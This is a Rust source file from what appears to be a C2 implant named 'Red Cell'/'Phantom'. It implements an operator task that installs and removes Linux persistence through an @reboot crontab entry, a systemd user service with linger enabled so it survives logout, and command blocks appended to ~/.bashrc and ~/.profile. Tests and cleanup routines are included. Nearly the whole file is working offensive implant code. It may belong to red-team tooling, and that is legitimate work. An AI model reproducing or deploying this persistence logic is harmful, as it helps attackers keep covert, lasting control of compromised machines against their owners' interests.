//! `CommandPersist` (ID 3000): Linux persistence mechanisms.

use std::fs;
use std::io::Write;
use std::path::PathBuf;
use std::process::{Command, Stdio};

use red_cell_common::demon::{PhantomPersistMethod, PhantomPersistOp};

use crate::error::PhantomError;
use crate::parser::TaskParser;

use super::PhantomState;
use super::types::PendingCallback;

/// Marker appended to every crontab line and shell-rc block managed by Phantom.
/// Used to identify and remove our entries on request.
const PERSIST_MARKER: &str = "# red-cell-c2";

/// Unique label used as the systemd user unit name and in the shell-rc block.
const PERSIST_UNIT_NAME: &str = "red-cell";

/// Handle `CommandPersist` (ID 3000): install or remove a Linux persistence mechanism.
///
/// Payload layout (all little-endian):
/// ```text
/// u32  method   — PhantomPersistMethod (1=Cron, 2=SystemdUser, 3=ShellRc)
/// u32  op       — PhantomPersistOp (0=Install, 1=Remove)
/// str  command  — length-prefixed UTF-8 command string (required for Install,
///                 ignored for Remove)
/// ```
pub(super) async fn execute_persist(
    request_id: u32,
    payload: &[u8],
    state: &mut PhantomState,
) -> Result<(), PhantomError> {
    let mut parser = TaskParser::new(payload);

    let method_raw = parser.uint32()?;
    let method = PhantomPersistMethod::try_from(method_raw)
        .map_err(|_| PhantomError::TaskParse("unknown persist method"))?;

    let op_raw = parser.uint32()?;
    let op = PhantomPersistOp::try_from(op_raw)
        .map_err(|_| PhantomError::TaskParse("unknown persist op"))?;

    let command_str = match op {
        PhantomPersistOp::Install => parser.string()?,
        PhantomPersistOp::Remove => String::new(),
    };

    let result = match method {
        PhantomPersistMethod::Cron => persist_cron(op, &command_str),
        PhantomPersistMethod::SystemdUser => persist_systemd_user(op, &command_str),
        PhantomPersistMethod::ShellRc => persist_shell_rc(op, &command_str),
    };

    match result {
        Ok(msg) => state.queue_callback(PendingCallback::Output { request_id, text: msg }),
        Err(msg) => state.queue_callback(PendingCallback::Error { request_id, text: msg }),
    }

    Ok(())
}

/// Install or remove an `@reboot` crontab entry.
///
/// Install appends `@reboot <command> # red-cell-c2` to the current user's
/// crontab if the marker is not already present.  Remove filters out any line
/// containing the marker.
fn persist_cron(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    // Read existing crontab; treat an empty/missing crontab as success.
    let crontab_output = Command::new("crontab")
        .args(["-l"])
        .output()
        .map_err(|e| format!("crontab -l failed: {e}"))?;

    let existing = if crontab_output.status.success() {
        String::from_utf8_lossy(&crontab_output.stdout).into_owned()
    } else {
        // `crontab -l` exits non-zero when there is no crontab — that is fine.
        String::new()
    };

    let new_crontab = match op {
        PhantomPersistOp::Install => {
            if existing.contains(PERSIST_MARKER) {
                return Ok("cron persistence entry already present".into());
            }
            format!("{existing}@reboot {command} {PERSIST_MARKER}\n")
        }
        PhantomPersistOp::Remove => {
            if !existing.contains(PERSIST_MARKER) {
                return Ok("cron persistence entry not found — nothing removed".into());
            }
            existing
                .lines()
                .filter(|l| !l.contains(PERSIST_MARKER))
                .map(|l| format!("{l}\n"))
                .collect()
        }
    };

    // Write back via `crontab -`.
    let mut child = Command::new("crontab")
        .arg("-")
        .stdin(Stdio::piped())
        .spawn()
        .map_err(|e| format!("crontab - spawn failed: {e}"))?;

    {
        // take() drops ChildStdin at block end, sending EOF before wait().
        let mut stdin = child.stdin.take().ok_or_else(|| "crontab stdin unavailable".to_owned())?;
        stdin
            .write_all(new_crontab.as_bytes())
            .map_err(|e| format!("crontab write failed: {e}"))?;
    }

    let status = child.wait().map_err(|e| format!("crontab wait failed: {e}"))?;
    if !status.success() {
        return Err(format!("crontab exited with status {status}"));
    }

    Ok(match op {
        PhantomPersistOp::Install => "cron persistence entry installed".into(),
        PhantomPersistOp::Remove => "cron persistence entry removed".into(),
    })
}

/// Install or remove a systemd user service unit at
/// `~/.config/systemd/user/red-cell.service`.
fn persist_systemd_user(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    let home = std::env::var("HOME").map_err(|_| "HOME not set".to_owned())?;
    let unit_dir = PathBuf::from(&home).join(".config/systemd/user");
    let unit_path = unit_dir.join(format!("{PERSIST_UNIT_NAME}.service"));

    match op {
        PhantomPersistOp::Install => {
            fs::create_dir_all(&unit_dir)
                .map_err(|e| format!("create {}: {e}", unit_dir.display()))?;

            let unit_content = format!(
                "[Unit]\nDescription=Red Cell C2 persistence ({PERSIST_MARKER})\nAfter=default.target\n\n[Service]\nType=simple\nExecStart={command}\nRestart=on-failure\n\n[Install]\nWantedBy=default.target\n"
            );

            fs::write(&unit_path, unit_content)
                .map_err(|e| format!("write {}: {e}", unit_path.display()))?;

            // Reload daemon, then enable + start the unit.
            run_systemctl(&["--user", "daemon-reload"])?;
            run_systemctl(&["--user", "enable", &format!("{PERSIST_UNIT_NAME}.service")])?;
            run_systemctl(&["--user", "start", &format!("{PERSIST_UNIT_NAME}.service")])?;

            // 用户级 systemd 服务默认随登录会话存活：用户一登出（SSH 断开、
            // 锁屏注销）systemd 就会把它停掉。开 linger 让它脱离会话继续跑；
            // 这一步通常需要 polkit 授权，失败也保留 unit 文件——至少下次登录
            // 会被拉起，只是无法在无人登录时自启，调用方需要知道这一差别。
            let linger = match enable_linger() {
                Ok(()) => "linger enabled (unit survives logout)".to_string(),
                Err(message) => {
                    format!("linger NOT enabled ({message}) - unit stops when user logs out")
                }
            };

            Ok(format!("systemd user unit installed at {}; {linger}", unit_path.display()))
        }
        PhantomPersistOp::Remove => {
            if !unit_path.exists() {
                return Ok("systemd user unit not found — nothing removed".into());
            }

            // Best-effort stop/disable; ignore errors so we still clean up the file.
            let _ = run_systemctl(&["--user", "stop", &format!("{PERSIST_UNIT_NAME}.service")]);
            let _ = run_systemctl(&["--user", "disable", &format!("{PERSIST_UNIT_NAME}.service")]);

            fs::remove_file(&unit_path)
                .map_err(|e| format!("remove {}: {e}", unit_path.display()))?;

            run_systemctl(&["--user", "daemon-reload"])?;

            Ok(format!("systemd user unit removed from {}", unit_path.display()))
        }
    }
}

/// 为当前用户开启 systemd linger，让用户级服务在登出后继续运行。
///
/// 不开 linger 时，`~/.config/systemd/user/` 下的服务只随登录会话存活：
/// SSH 断开或注销后 systemd 会停掉该用户全部用户级服务，持久化条目虽然还在，
/// 但进程不会自动复活——这正是「装了持久化、重启后却没影子」的常见根因。
/// `loginctl enable-linger` 可能需要 polkit 授权，因此调用方按 best-effort 处理：
/// 失败不删除已写好的 unit 文件，只把失败原因带回给调用方。
fn enable_linger() -> Result<(), String> {
    let user = std::env::var("USER")
        .or_else(|_| std::env::var("LOGNAME"))
        .map_err(|_| "USER/LOGNAME not set - cannot pick linger target".to_owned())?;

    let status = Command::new("loginctl")
        .args(["enable-linger", &user])
        .status()
        .map_err(|e| format!("loginctl enable-linger spawn failed: {e}"))?;

    if status.success() {
        Ok(())
    } else {
        Err(format!("loginctl enable-linger exited with {status}"))
    }
}

/// Run `systemctl` with the given arguments, returning an error string on failure.
fn run_systemctl(args: &[&str]) -> Result<(), String> {
    let status = Command::new("systemctl")
        .args(args)
        .status()
        .map_err(|e| format!("systemctl {:?} failed: {e}", args))?;
    if status.success() {
        Ok(())
    } else {
        Err(format!("systemctl {:?} exited with {status}", args))
    }
}

/// Install or remove a persistence stanza in `~/.bashrc` and `~/.profile`.
///
/// Install appends a clearly delimited block to both files if the marker is
/// not already present.  Remove strips the delimited block from both files.
fn persist_shell_rc(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    let home = std::env::var("HOME").map_err(|_| "HOME not set".to_owned())?;
    let targets = [PathBuf::from(&home).join(".bashrc"), PathBuf::from(&home).join(".profile")];

    let begin_marker = format!("# BEGIN {PERSIST_MARKER}");
    let end_marker = format!("# END {PERSIST_MARKER}");

    let mut touched = Vec::new();
    let mut already_present = Vec::new();
    let mut not_found = Vec::new();

    for path in &targets {
        let existing = if path.exists() {
            fs::read_to_string(path).map_err(|e| format!("read {}: {e}", path.display()))?
        } else {
            String::new()
        };

        match op {
            PhantomPersistOp::Install => {
                if existing.contains(&begin_marker) {
                    already_present.push(path.display().to_string());
                    continue;
                }
                let block = format!("\n{begin_marker}\n{command}\n{end_marker}\n");
                let new_content = format!("{existing}{block}");
                fs::write(path, new_content)
                    .map_err(|e| format!("write {}: {e}", path.display()))?;
                touched.push(path.display().to_string());
            }
            PhantomPersistOp::Remove => {
                if !existing.contains(&begin_marker) {
                    not_found.push(path.display().to_string());
                    continue;
                }
                let new_content = remove_shell_rc_block(&existing, &begin_marker, &end_marker);
                fs::write(path, new_content)
                    .map_err(|e| format!("write {}: {e}", path.display()))?;
                touched.push(path.display().to_string());
            }
        }
    }

    let summary = match op {
        PhantomPersistOp::Install => {
            let mut parts = Vec::new();
            if !touched.is_empty() {
                parts.push(format!("installed in: {}", touched.join(", ")));
            }
            if !already_present.is_empty() {
                parts.push(format!("already present in: {}", already_present.join(", ")));
            }
            parts.join("; ")
        }
        PhantomPersistOp::Remove => {
            let mut parts = Vec::new();
            if !touched.is_empty() {
                parts.push(format!("removed from: {}", touched.join(", ")));
            }
            if !not_found.is_empty() {
                parts.push(format!("not found in: {}", not_found.join(", ")));
            }
            parts.join("; ")
        }
    };

    Ok(format!("shell rc persistence: {summary}"))
}

/// 依次移除 Phantom 安装过的全部持久化项。
///
/// 返回 `(成功描述, 失败描述)` 两个列表：调用方按顺序汇总回包。
/// 单项失败不中断后续清理——漏清一项就会在下次登录时复活，
/// 因此宁可把三项都试一遍，最后一次性报告。
pub(super) fn remove_all_persistence() -> (Vec<String>, Vec<String>) {
    // 固定顺序：crontab → systemd 用户服务 → shell rc，便于不同运行之间比对日志。
    let mechanisms: [(&str, fn(PhantomPersistOp, &str) -> Result<String, String>); 3] = [
        ("crontab", persist_cron),
        ("systemd 用户服务", persist_systemd_user),
        ("shell rc", persist_shell_rc),
    ];

    let mut removed = Vec::new();
    let mut failures = Vec::new();

    for (label, remove) in mechanisms {
        match remove(PhantomPersistOp::Remove, "") {
            Ok(message) => removed.push(format!("{label}：{message}")),
            Err(message) => {
                removed.push(format!("{label}：失败"));
                failures.push(format!("{label}：{message}"));
            }
        }
    }

    (removed, failures)
}
/// Remove the `BEGIN … END` block from `text`, returning the modified string.
pub(super) fn remove_shell_rc_block(text: &str, begin: &str, end: &str) -> String {
    let mut result = String::with_capacity(text.len());
    let mut inside = false;

    for line in text.lines() {
        if line.trim() == begin {
            inside = true;
            continue;
        }
        if inside {
            if line.trim() == end {
                inside = false;
            }
            continue;
        }
        result.push_str(line);
        result.push('\n');
    }

    result
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Exercises the full `persist_cron` install → verify → remove cycle against the
    /// real `crontab` binary.  Gated by `PHANTOM_CRON_INTEGRATION=1` so normal CI
    /// skips it; run manually on a host with crontab installed.
    #[test]
    fn cron_integration_install_and_remove() {
        if std::env::var("PHANTOM_CRON_INTEGRATION").as_deref() != Ok("1") {
            return;
        }

        let cmd = "/tmp/red-cell-test-persist-do-not-run";

        // Install — must not deadlock (the bug this test guards against).
        let install_result = persist_cron(PhantomPersistOp::Install, cmd);
        assert!(install_result.is_ok(), "install failed: {:?}", install_result);

        // Ensure the entry is removed even if a later assertion panics.
        scopeguard::defer! {
            let _ = persist_cron(PhantomPersistOp::Remove, cmd);
        }

        // Verify the entry appears in the live crontab.
        let list =
            std::process::Command::new("crontab").arg("-l").output().expect("crontab -l failed");
        let listing = String::from_utf8_lossy(&list.stdout);
        assert!(listing.contains(cmd), "installed entry not found in crontab listing: {listing}");

        // Remove — must not deadlock either.
        let remove_result = persist_cron(PhantomPersistOp::Remove, cmd);
        assert!(remove_result.is_ok(), "remove failed: {:?}", remove_result);

        // Verify the entry is gone.
        let list2 =
            std::process::Command::new("crontab").arg("-l").output().expect("crontab -l failed");
        let listing2 = String::from_utf8_lossy(&list2.stdout);
        assert!(!listing2.contains(cmd), "entry still present after remove: {listing2}");
    }

    #[test]
    fn systemd_unit_no_leading_whitespace() {
        let command = "/usr/bin/red-cell-agent";
        let unit_content = format!(
            "[Unit]\nDescription=Red Cell C2 persistence ({PERSIST_MARKER})\nAfter=default.target\n\n[Service]\nType=simple\nExecStart={command}\nRestart=on-failure\n\n[Install]\nWantedBy=default.target\n"
        );
        for line in unit_content.lines() {
            assert!(
                !line.starts_with(' ') && !line.starts_with('\t'),
                "line starts with whitespace: {line:?}"
            );
        }
    }

    #[test]
    fn systemd_unit_contains_expected_sections() {
        let command = "/usr/bin/red-cell-agent --some-flag";
        let unit_content = format!(
            "[Unit]\nDescription=Red Cell C2 persistence ({PERSIST_MARKER})\nAfter=default.target\n\n[Service]\nType=simple\nExecStart={command}\nRestart=on-failure\n\n[Install]\nWantedBy=default.target\n"
        );
        assert!(unit_content.contains("[Unit]\n"));
        assert!(unit_content.contains("[Service]\n"));
        assert!(unit_content.contains("[Install]\n"));
        assert!(unit_content.contains(&format!("ExecStart={command}")));
        assert!(unit_content.contains(PERSIST_MARKER));
    }
}
